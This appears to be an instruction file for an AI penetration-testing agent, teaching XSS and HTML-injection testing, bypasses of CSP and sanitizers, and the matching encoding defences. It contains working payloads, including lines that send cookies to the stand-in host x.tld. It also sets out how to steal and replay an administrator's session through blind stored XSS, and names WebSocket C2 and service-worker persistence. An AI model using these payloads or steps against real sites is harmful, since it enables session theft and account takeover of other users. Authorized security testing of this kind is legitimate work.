---
name: xss
description: XSS and HTML injection testing covering reflected, stored, DOM-based, blind/victim-triggered out-of-band, and normalization-dependent vectors
---

# XSS

Cross-site scripting persists because context, parser, and framework edges are complex. Treat every user-influenced string as untrusted until it is strictly encoded for the exact sink and guarded by runtime policy (CSP/Trusted Types).

## Attack Surface

**Types**
- Reflected, stored, and DOM-based XSS across web/mobile/desktop shells
- Scriptless HTML injection and second-order render paths

**Contexts**
- HTML, attribute, URL, JS, CSS, SVG/MathML, Markdown, PDF

**Frameworks**
- React/Vue/Angular/Svelte sinks, template engines, SSR/ISR

**Defenses to Bypass**
- CSP/Trusted Types, DOMPurify, framework auto-escaping
- Decode, normalization, sanitization, and encoding order

## Injection Points

**Server Render**
- Templates (Jinja/EJS/Handlebars), SSR frameworks, email/PDF renderers

**Client Render**
- `innerHTML`/`outerHTML`/`insertAdjacentHTML`, template literals
- `dangerouslySetInnerHTML`, `v-html`, `$sce.trustAsHtml`, Svelte `{@html}`

**URL/DOM**
- `location.hash`/`search`, `document.referrer`, base href, `data-*` attributes

**Events/Handlers**
- `onerror`/`onload`/`onfocus`/`onclick` and `javascript:` URL handlers

**Cross-Context**
- postMessage payloads, WebSocket messages, local/sessionStorage, IndexedDB

**File/Metadata**
- Image/SVG/XML names and EXIF, office documents processed server/client

## Context Encoding Rules

- **HTML text**: encode `< > & " '`
- **Attribute value**: encode `" ' < > &` and ensure attribute quoted; avoid unquoted attributes
- **URL/JS URL**: encode and validate scheme (allowlist https/mailto/tel); disallow javascript/data
- **JS string**: escape quotes, backslashes, newlines; prefer `JSON.stringify`
- **CSS**: avoid injecting into style; sanitize property names/values; beware `url()` and `expression()`
- **SVG/MathML**: treat as active content; many tags execute via onload or animation events

## Key Vulnerabilities

### DOMPurify Live-Node Sanitization

Distinguish HTML-string input from live DOM objects sanitized with `IN_PLACE`. Resolve the deployed DOMPurify build and check relevant upstream advisories; a controlled observable `nodeName` is one live-node bypass mechanism. Trace same-origin foreign nodes or `adoptNode()` into this mode before selecting the bypass ([example advisory](https://github.com/cure53/DOMPurify/security/advisories/GHSA-x4vx-rjvf-j5p4)).

### Scriptless HTML Injection

Do not require JavaScript execution before you report HTML injection. Prove that the browser creates attacker-controlled markup and a concrete security effect.

Test base or form target changes, external requests, deceptive content, DOM clobbering through `id` or `name`, and dangling markup. Report XSS only when you prove a script-capable execution path. Do not dismiss HTML injection only because CSP blocks scripts.

### Unicode Normalization

Test normalization only when the target performs it. NFKC can fold fullwidth delimiters such as `＜` and `＞` into HTML syntax.

Map validation, normalization, sanitization, encoding, and parsing in order. Start with the harmless canary `＜h1 id="strix-nfkc"＞marker＜/h1＞`.

Report a bypass only when normalization creates dangerous syntax that reaches an unprotected sink. Load `semantic_confusion` when components interpret the value differently.

### Second-Order Rendering

Follow stored values into previews, administrative pages, email, exports, and hydration. Record which stage transforms and parses the value. When that later stage renders in another role's browser you cannot see, treat it as blind stored XSS — see *Blind / Out-of-Band Stored XSS*.

### DOM XSS

**Sources**
- `location.*` (hash/search), `document.referrer`, postMessage, storage, service worker messages

**Sinks**
- `innerHTML`/`outerHTML`/`insertAdjacentHTML`, `document.write`
- `setAttribute`, `setTimeout`/`setInterval` with strings
- `eval`/`Function`, `new Worker` with blob URLs

**Vulnerable Pattern**
```javascript
const q = new URLSearchParams(location.search).get('q');
results.innerHTML = `<li>${q}</li>`;
```
Exploit: `?q=<img src=x onerror=fetch('//x.tld/'+document.domain)>`

### Mutation XSS

Leverage parser repairs to morph safe-looking markup into executable code (e.g., noscript, malformed tags):
```html
<noscript><p title="</noscript><img src=x onerror=alert(1)>
<form><button formaction=javascript:alert(1)>
```

### Template Injection

Server or client templates evaluating expressions (AngularJS legacy, Handlebars helpers, lodash templates):
```
{{constructor.constructor('fetch(`//x.tld?c=`+document.cookie)')()}}
```

### CSP Bypass

- Weak policies: missing nonces/hashes, wildcards, `data:` `blob:` allowed, inline events allowed
- Script gadgets: JSONP endpoints, libraries exposing function constructors
- Import maps or modulepreload lax policies
- Base tag injection to retarget relative script URLs
- Dynamic module import with allowed origins

### Trusted Types Bypass

- Custom policies returning unsanitized strings; abuse policy whitelists
- Sinks not covered by Trusted Types (CSS, URL handlers) and pivot via gadgets

## Blind / Out-of-Band Stored XSS (Victim-Triggered)

The dangerous sink for stored input is often a page **you cannot see**: an admin panel, a moderation or review queue, a support-desk back-office, an emailed notification, or a server-side PDF/report render. The value executes later, in another role's authenticated browser, triggered by that actor — not in your own session. **Absence of execution in your session is not evidence of safety**, and an ACL that hides the staff/admin view from your account does not mean the payload will not run there. When your input is stored and rendered to someone else, treat it as a live blind-XSS candidate and prove it out-of-band.

### Find the victim

- Look for state that hands your input to another role: "under review / pending approval" states, staff/admin/moderation/support queues, `/review`, `/admin`, `/support`, notification or digest emails, export/PDF generators, webhook previews.
- Automated viewers are common and run on a schedule — a reviewer or triage worker that polls a queue every few seconds, a mailbox that auto-opens messages, a thumbnailer. The delay is the poll/visit interval; the callback is not immediate.
- Record the exact rendered field and the role that reads it (e.g. a rich-text field stored without sanitization and shown on an internal-only review page).

### Payload: use the victim's session, do not alert

A reflected `alert()` proves nothing here — the victim is not you. Plant a payload that runs in the victim context and acts with the victim's privileges: read the artifact that context is authorized for and you are not (a session/token endpoint, a privileged API response, a non-`HttpOnly` cookie, a CSRF token, the victim-only DOM), then get it back to you. Prefer `fetch`/`navigator.sendBeacon` over image beacons. If CSP blocks inline handlers, pivot to an allowed gadget (see CSP Bypass) or exfiltrate scriptlessly via a dangling-markup / form-target leak.

### Pick an exfiltration channel the victim can actually reach

Do not assume the victim can connect to a host you control — a bot on a segmented internal network usually cannot reach your sandbox or the public internet. Choose the channel by what the victim can reach:

- **Through the application (most reliable; needs no inbound reachability).** Have the victim's own session write the stolen secret into a resource *you* can read back — a comment/reply, a profile or notes field, a new ticket, any record the victim can create and your account can view. You both already reach the app, so this crosses network segments that a direct callback cannot. Then poll that resource and read the secret out.
- **External callback (only when the victim can reach you).** For an internet-facing victim, use OAST — `interactsh-client -v` — put the generated domain in the payload and watch its stdout for the DNS/HTTP hit (the pattern the `ssrf` and `xxe` skills use). For an internal victim that can reach your sandbox, host your own listener on a victim-reachable interface and use that address in the payload:
  ```bash
  ip -4 addr                     # your reachable address on the target network
  python3 -m http.server 8000    # or: nc -lkp 8000
  ```
  Confirm reachability before relying on it (e.g. point a known server-side SSRF at the listener); if nothing arrives, fall back to the application channel.

### Trigger, wait, then pivot

1. Submit/queue the item carrying the payload.
2. **Wait and poll for the result.** Poll the resource you exfiltrated into (or the listener). The result arrives after the victim's next visit/poll cycle, not instantly — do not conclude failure before at least one full interval, and re-trigger if the queue item was skipped or its state reset.
3. On the callback, take the captured artifact (token/cookie/response) and **replay it** against what the victim could reach — the privileged API behind that session is usually the real objective. Completing that replay is the exploitation to prove and report, not the stored-markup PoC alone.

## Polyglot Payloads

Keep a compact set tuned per context:
- **HTML node**: `<svg onload=alert(1)>`
- **Attr quoted**: `" autofocus onfocus=alert(1) x="`
- **Attr unquoted**: `onmouseover=alert(1)`
- **JS string**: `"-alert(1)-"`
- **URL**: `javascript:alert(1)`

## Framework-Specific

### React

- Primary sink: `dangerouslySetInnerHTML`
- Secondary: setting event handlers or URLs from untrusted input
- Bypass patterns: unsanitized HTML through libraries; custom renderers using innerHTML

### Vue

- Sinks: `v-html` and dynamic attribute bindings
- SSR hydration mismatches can re-interpret content

### Angular

- Legacy expression injection (pre-1.6)
- `$sce` trust APIs misused to whitelist attacker content

### Svelte

- Sinks: `{@html}` and dynamic attributes

### Markdown/Richtext

- Renderers often allow HTML passthrough; plugins may re-enable raw HTML
- Sanitize post-render; forbid inline HTML or restrict to safe whitelist

## Special Contexts

### Email

- Most clients strip scripts but allow CSS/remote content
- Use CSS/URL tricks only if relevant; avoid assuming JS execution

### PDF and Docs

- PDF engines may execute JS in annotations or links
- Test `javascript:` in links and submit actions

### File Uploads

- SVG/HTML uploads served with `text/html` or `image/svg+xml` can execute inline
- Verify content-type and `Content-Disposition: attachment`
- Mixed MIME and sniffing bypasses; ensure `X-Content-Type-Options: nosniff`

## Post-Exploitation

- Session/token exfiltration: prefer fetch/XHR over image beacons for reliability
- Real-time control: WebSocket C2 with strict command set
- Persistence: service worker registration; localStorage/script gadget re-injection
- Impact: role hijack, CSRF chaining, internal port scan via fetch, credential phishing overlays

## Testing Methodology

1. **Identify sources** - URL/query/hash/referrer, postMessage, storage, WebSocket, server JSON
2. **Trace transformations and sinks** - Record decoding, normalization, sanitization, reparsing, and the final sink
3. **Classify context** - HTML node, attribute, URL, script block, event handler, JS eval-like, CSS, SVG
4. **Assess defenses** - Output encoding, sanitizer, CSP, Trusted Types, DOMPurify config
5. **Craft payloads** - Minimal payloads per context with encoding/whitespace/casing variants
6. **Multi-channel** - Test across REST, GraphQL, WebSocket, SSE, service workers

## Validation

1. Provide minimal payload and context (sink type) with before/after DOM or network evidence
2. Record the original and transformed value when decoding or normalization affects the result
3. Demonstrate cross-browser execution where relevant or explain parser-specific behavior
4. Show bypass of stated defenses (sanitizer settings, CSP/Trusted Types) with proof
5. Separate HTML injection from XSS and state the proven capability
6. Quantify impact beyond alert: data accessed, action performed, persistence achieved

## False Positives

- Reflected content safely encoded in the exact context
- (Stored input only) safe encoding in *your* view does not clear it — the value may still render raw to an admin/review/support actor; confirm out-of-band before dismissing (see *Blind / Out-of-Band Stored XSS*)
- CSP with nonces/hashes and no inline/event handlers
- Trusted Types enforced on sinks; DOMPurify in strict mode with URI allowlists
- Scriptable contexts disabled (no HTML pass-through, safe URL schemes enforced)
- The target does not perform the claimed normalization or decode
- A normalized value is safely encoded before the final sink

## Impact

- Session hijacking and credential theft
- Account takeover via token exfiltration
- CSRF chaining for state-changing actions
- Malware distribution and phishing
- Persistent compromise via service workers

## Pro Tips

1. Start with context classification, not payload brute force
2. Use DOM instrumentation to log sink usage; it reveals unexpected flows
3. Keep a small, curated payload set per context and iterate with encodings
4. Validate defenses by configuration inspection and negative tests
5. Prefer impact-driven PoCs (exfiltration, CSRF chain) over alert boxes
6. Treat SVG/MathML as first-class active content; test separately
7. Re-run tests under different transports and render paths (SSR vs CSR vs hydration)
8. Test CSP/Trusted Types as features: attempt to violate policy and record the violation reports

## Summary

Context, transformation order, and sink decide whether input becomes text, markup, or executable code. Prove HTML injection separately from XSS, and validate every render path. Encode for the exact context and verify at runtime with CSP/Trusted Types. Small payloads with strong evidence beat payload catalogs.
